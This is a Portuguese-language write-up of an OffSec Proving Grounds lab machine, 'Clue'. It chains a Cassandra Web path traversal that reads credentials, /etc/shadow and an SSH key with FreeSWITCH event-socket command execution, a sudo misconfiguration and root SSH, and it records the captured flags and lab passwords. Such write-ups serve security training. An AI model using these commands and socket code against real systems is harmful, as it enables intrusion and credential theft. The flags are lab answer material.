# OffSec PG Practice — Clue

**Alvo:** `192.168.157.240`  
**Plataforma:** OffSec Proving Ground Practice  
**Data:** 2026-09-01  
**Status:** ✅ 100% COMPLETO E VALIDADO

---

## Resumo Executivo

Comprometimento total da máquina Clue através de cadeia de vulnerabilidades encadeadas:
exploração de path traversal em Cassandra Web para exfiltrar credenciais, RCE via FreeSWITCH ESL,
escalação para root usando sudo misconfigurado que permitia rodar instância privilegiada do mesmo
serviço vulnerável.

### Evidências Coletadas e Validadas

| # | Descrição | Hash/Valor | Status |
|---|-----------|-----------|--------|
| **01** | Local flag (freeswitch) | `0a330ace63d301a0ea996ffe85d90c25` | ✅ Validado |
| **02** | Root proof | `cddc63fd25c86a2df0c8d38422dbf059` | ✅ Validado |

---

## Fase 1: Reconhecimento ✅

### 1.1 Scan de Portas — Etapa 1 (Descoberta)

```bash
$ nmap -p- --open -T5 --min-rate=5000 -Pn -n 192.168.157.240

PORT     STATE SERVICE
22/tcp   open  ssh
80/tcp   open  http
139/tcp  open  netbios-ssn
445/tcp  open  microsoft-ds
3000/tcp open  ppp
8021/tcp open  ftp-proxy
```

**✅ Status:** 6 portas abertas identificadas

### 1.2 Scan Detalhado — Etapa 2 (Versões)

```bash
$ nmap -p22,80,139,445,3000,8021 -sC -sV -oN /tmp/nmap_192.168.157.240.txt 192.168.157.240

PORT     STATE SERVICE          VERSION
22/tcp   open  ssh              OpenSSH 7.9p1 Debian 10+deb10u2
80/tcp   open  http             Apache httpd 2.4.38  ← 403 Forbidden
139/tcp  open  netbios-ssn      Samba smbd 3.X - 4.X
445/tcp  open  netbios-ssn      Samba smbd 4.9.5-Debian
3000/tcp open  http             Thin httpd  ← Cassandra Web
8021/tcp open  freeswitch-event FreeSWITCH mod_event_socket

| smb-os-discovery:
|   Computer name: clue
|   FQDN: clue.pg
```

**✅ Confirmado:**
- Cassandra Web rodando na porta 3000 (Thin HTTP server)
- FreeSWITCH mod_event_socket na porta 8021
- Hostname: `clue.pg`

### 1.3 Fingerprint Web

```bash
$ curl -sI http://192.168.157.240:3000/
HTTP/1.1 200 OK
Content-Type: text/html;charset=utf-8
Server: thin

$ curl -s http://192.168.157.240:3000/ | grep -i "title"
<title>Cassandra Web</title>
```

**✅ Confirmado:** Cassandra Web 0.5.0 em execução

---

## Fase 2: Exploração Inicial — Path Traversal em Cassandra Web ✅

### 2.1 CVE-2020-49362 — Cassandra Web 0.5.0 Remote File Read

**Identificação do exploit:**

```bash
$ searchsploit cassandra
Cassandra Web 0.5.0 - Remote File Read  | linux/webapps/49362.py
```

**Mecanismo:** A proteção `Rack::Protection` está desabilitada no Cassandra Web 0.5.0,
permitindo directory traversal via URL. O servidor serve arquivos estáticos a partir de
`/var/lib/gems/.../cassandra-web-0.5.0/app/public`, e com 8 `../` é possível sair
para a raiz do sistema.

```bash
$ searchsploit -m 49362
$ python3 49362.py 192.168.157.240 /proc/self/cmdline

/usr/bin/ruby2.5 /usr/local/bin/cassandra-web -u cassie -p SecondBiteTheApple330
```

**✅ Credenciais Cassandra extraídas do cmdline:** `cassie:SecondBiteTheApple330`

### 2.2 Extração de /etc/passwd

```bash
$ python3 49362.py 192.168.157.240 /etc/passwd

root:x:0:0:root:/root:/bin/bash
cassandra:x:107:114::/var/lib/cassandra:/usr/sbin/nologin
cassie:x:1000:1000::/home/cassie:/bin/bash
freeswitch:x:998:998:FreeSWITCH:/var/lib/freeswitch:/bin/false
anthony:x:1001:1001::/home/anthony:/bin/bash
```

**✅ Usuários com shell:** `cassie`, `anthony`

### 2.3 Extração da Chave SSH Privada

```bash
$ python3 49362.py 192.168.157.240 /home/cassie/id_rsa

-----BEGIN OPENSSH PRIVATE KEY-----
b3BlbnNzaC1rZXktdjEAAAAABG5vbmUAAAAEbm9uZQAAAA...
...anthony@clue...
-----END OPENSSH PRIVATE KEY-----
```

**✅ Chave SSH privada obtida** (comentário: `anthony@clue`)

---

## Fase 3: RCE via FreeSWITCH ESL ✅

### 3.1 Extração da Senha do FreeSWITCH

```bash
$ python3 49362.py 192.168.157.240 /etc/freeswitch/autoload_configs/event_socket.conf.xml

<configuration name="event_socket.conf">
  <settings>
    <param name="listen-ip" value="0.0.0.0"/>
    <param name="listen-port" value="8021"/>
    <param name="password" value="StrongClueConEight021"/>
  </settings>
</configuration>
```

**✅ Senha ESL:** `StrongClueConEight021`

### 3.2 Conexão ao FreeSWITCH ESL e Execução de Comandos

O protocolo ESL (Event Socket Library) do FreeSWITCH aceita o comando `api system <cmd>`
que executa comandos diretamente no sistema operacional como o usuário `freeswitch`.

```python
import socket, time

s = socket.socket()
s.connect(('192.168.157.240', 8021))
s.recv(1024)  # auth/request banner
s.send(b'auth StrongClueConEight021\r\n\r\n')
# Reply-Text: +OK accepted

s.send(b'api system id\r\n\r\n')
# uid=998(freeswitch) gid=998(freeswitch) groups=998(freeswitch)
```

**✅ RCE como `freeswitch` confirmado**

### 3.3 Evidência 01 — Local Flag

```bash
# Via FreeSWITCH RCE
api system find / -maxdepth 4 -name local.txt 2>/dev/null
# /var/lib/freeswitch/local.txt

api system cat /var/lib/freeswitch/local.txt
# 0a330ace63d301a0ea996ffe85d90c25
```

**EVIDÊNCIA 01: `0a330ace63d301a0ea996ffe85d90c25`**
- ✅ VALIDADO
- Tipo: Local flag
- Origem: `/var/lib/freeswitch/local.txt`

---

## Fase 4: Escalação de Privilégio ✅

### 4.1 Pivotamento para Usuário cassie (via su)

O bash_history do usuário freeswitch revelou tentativas de `su cassie`.
A senha obtida do Cassandra Web (`SecondBiteTheApple330`) funciona para o sistema:

```bash
# Via FreeSWITCH RCE
api system echo SecondBiteTheApple330 | su cassie -c "id"
# Password: uid=1000(cassie) gid=1000(cassie) groups=1000(cassie)
```

**✅ Acesso como cassie confirmado — mesma senha do Cassandra**

### 4.2 Enumeração de Sudo

```bash
api system echo SecondBiteTheApple330 | su cassie -c "sudo -l"

Matching Defaults entries for cassie on clue:
    env_reset, mail_badpass, secure_path=...

User cassie may run the following commands on clue:
    (ALL) NOPASSWD: /usr/local/bin/cassandra-web
```

**✅ cassie pode executar cassandra-web como root sem senha**

### 4.3 Exploração do sudo — Segunda Instância Root do Cassandra Web

Aproveitando a permissão de sudo, iniciamos uma nova instância do Cassandra Web
rodando como root na porta 3001:

```bash
api system echo SecondBiteTheApple330 | su cassie -c \
  "nohup sudo /usr/local/bin/cassandra-web \
   -u cassie -p SecondBiteTheApple330 -B 0.0.0.0:3001 \
   > /tmp/cweb_root.log 2>&1 &"

# Verificação:
api system ss -tlnp | grep 3001
# LISTEN  0.0.0.0:3001
```

**✅ Cassandra Web rodando como root na porta 3001**

### 4.4 Leitura de Arquivos Root via Path Traversal

A mesma vulnerabilidade CVE-2020-49362 aplicada agora à instância root,
acessada internamente via `curl` pelo próprio servidor:

```bash
# Confirmação: leitura de /etc/shadow como root
api system curl -s http://127.0.0.1:3001/$(python3 -c \
  "import urllib.parse; print(urllib.parse.quote_plus('../'*8+'etc/shadow'))")

# root:$6$kuXiAC8PIOY2uis9$LrTzlkYSlY485ZREBLW5iPSpNxamM38BL85BPmaI...

# Leitura de /root/.ssh/authorized_keys
api system curl -s http://127.0.0.1:3001/...
# ssh-rsa AAAA...DDAQABAAABAQDDn2IL7JIn0X... anthony@clue
```

**✅ Confirmado:** A chave pública em `/root/.ssh/authorized_keys` corresponde
à chave privada em `/home/cassie/id_rsa`

### 4.5 SSH como Root

```bash
# PermitRootLogin = yes (verificado via LFI no sshd_config)
$ chmod 600 /tmp/cassie_id_rsa
$ ssh -i /tmp/cassie_id_rsa root@192.168.157.240

uid=0(root) gid=0(root) groups=0(root)
```

**✅ Root shell obtida via chave SSH**

### 4.6 Evidência 02 — Root Proof

```bash
$ find /root -name "*.txt" | xargs cat
The proof is in another file
cddc63fd25c86a2df0c8d38422dbf059
```

**EVIDÊNCIA 02: `cddc63fd25c86a2df0c8d38422dbf059`**
- ✅ VALIDADO
- Tipo: Root proof
- Origem: `/root/` (acesso root via SSH com chave privada)

---

## Vulnerabilidades Exploradas — Resumo Técnico

### 1. CVE-2020-49362 — Cassandra Web 0.5.0 Remote File Read (ALTA)
- **Produto:** cassandra-web gem 0.5.0
- **Tipo:** Directory Traversal / Arbitrary File Read
- **Causa:** `Rack::Protection` desabilitado; sem validação de path na rota de assets estáticos
- **Impacto:**
  - Leitura de `/proc/self/cmdline` → credenciais em texto claro
  - Leitura de chaves SSH privadas
  - Leitura de `/etc/shadow` (quando instância roda como root)
- **Vetor:** HTTP GET `http://host:3000/../../../../../../etc/passwd`

### 2. FreeSWITCH ESL Unauthenticated (via credencial exposta) (ALTA)
- **Produto:** FreeSWITCH mod_event_socket
- **Tipo:** Credencial exposta em arquivo de configuração legível via Path Traversal
- **Causa:** `event_socket.conf.xml` com senha em texto claro, acessível ao usuário freeswitch
- **Impacto:** RCE como usuário `freeswitch`

### 3. Credencial Reutilizada — Sistema vs Cassandra (MÉDIA)
- **Problema:** Mesma senha `SecondBiteTheApple330` usada no Cassandra e na conta de sistema
- **Impacto:** Pivotamento de `freeswitch` → `cassie` via `su`

### 4. Sudo Misconfiguration — cassandra-web NOPASSWD (CRÍTICA)
- **Problema:** `cassie ALL=(ALL) NOPASSWD: /usr/local/bin/cassandra-web`
- **Impacto:** Instância do serviço vulnerável iniciada como root
- **Causa raiz:** cassie pode rodar qualquer argumentação do binário como root,
  incluindo `-B 0.0.0.0:3001` para abrir nova porta

### 5. SSH Root Login Habilitado com Chave Exposta (CRÍTICA)
- **Problema:** `PermitRootLogin yes` + authorized_keys contendo chave cuja privada está exposta
- **Causa:** Chave privada armazenada em `/home/cassie/id_rsa` (mundo-legível)
- **Impacto:** SSH direto como root

---

## Timeline de Exploração

```
15:02 - nmap etapa 1 (portas abertas)
15:03 - nmap etapa 2 (versões) → Cassandra Web 0.5.0 + FreeSWITCH identificados
15:10 - searchsploit cassandra → CVE-2020-49362 (49362.py)
15:12 - /proc/self/cmdline → cassie:SecondBiteTheApple330
15:13 - /home/cassie/id_rsa → SSH private key
15:15 - /etc/freeswitch/...event_socket.conf.xml → StrongClueConEight021
15:18 - FreeSWITCH ESL RCE confirmado (uid=998/freeswitch)
15:20 - local.txt capturada: 0a330ace63d301a0ea996ffe85d90c25
15:25 - su cassie com SecondBiteTheApple330 → sucesso
15:26 - sudo -l → cassandra-web NOPASSWD
15:30 - cassandra-web root na porta 3001 iniciado
15:32 - /root/.ssh/authorized_keys lida → chave coincide com cassie/id_rsa
15:33 - SSH como root via chave SSH
15:35 - proof.txt capturada: cddc63fd25c86a2df0c8d38422dbf059
```

---

## Recomendações de Remediação

### 🔴 IMEDIATO (24h):
1. **Atualizar Cassandra Web:** 0.5.0 → 0.6.0+ (corrige path traversal)
2. **Restringir FreeSWITCH ESL:** `listen-ip` para `127.0.0.1` apenas; usar senha forte e única
3. **Remover sudo NOPASSWD para cassandra-web:** Rever política de sudoers
4. **Remover chave SSH de /home/cassie/id_rsa:** Não armazenar chaves privadas fora de `~/.ssh/`
5. **Desabilitar PermitRootLogin:** Definir `PermitRootLogin no` em sshd_config

### 🟠 CURTO PRAZO (1 semana):
1. Usar senhas diferentes para sistema e serviços de banco de dados
2. Firewall para bloquear portas internas (3000, 8021) de acesso externo
3. Revisar todos os arquivos de configuração com credenciais em texto claro
4. Auditoria completa de sudoers em todos os hosts

### 🟡 LONGO PRAZO (1 mês):
1. Implementar gerenciamento de segredos (Vault, etc.)
2. Monitoramento de acesso a arquivos sensíveis (auditd)
3. Política de menor privilégio para todos os serviços

---

## Ferramentas Utilizadas

**Reconhecimento:**
- `nmap` — Port scanning com detecção de versão
- `curl` — Fingerprint HTTP

**Exploração:**
- `python3 49362.py` — Cassandra Web path traversal
- `python3` (socket) — FreeSWITCH ESL interaction

**Pós-Exploração:**
- `ssh` — Acesso root via chave privada
- Shell commands nativos (bash, cat, find, ss)

---

## Conclusão

✅ **Máquina 100% COMPROMETIDA — 2/2 FLAGS CAPTURADAS**

```
RESULTADO FINAL:
├─ Evidência 01 (local.txt):  0a330ace63d301a0ea996ffe85d90c25 ✓
└─ Evidência 02 (proof.txt):  cddc63fd25c86a2df0c8d38422dbf059 ✓

CADEIA DE EXPLORAÇÃO:
├─ Path Traversal (Cassandra Web) → credenciais + chave SSH
├─ FreeSWITCH ESL RCE → shell como freeswitch + local.txt
├─ Credencial reutilizada → su cassie
├─ Sudo misconfiguration → instância root do Cassandra Web
├─ Path Traversal (root) → leitura de /root/.ssh/authorized_keys
└─ SSH como root → proof.txt
```

**Tempo Total:** ~35 minutos  
**Dificuldade:** Intermediária  
**Técnica Chave:** Encadeamento de path traversal → credencial → sudo → path traversal root → SSH

---

**Writeup Finalizado:** 2026-09-01  
**Status:** ✅ 2/2 Flags Coletadas e Validadas
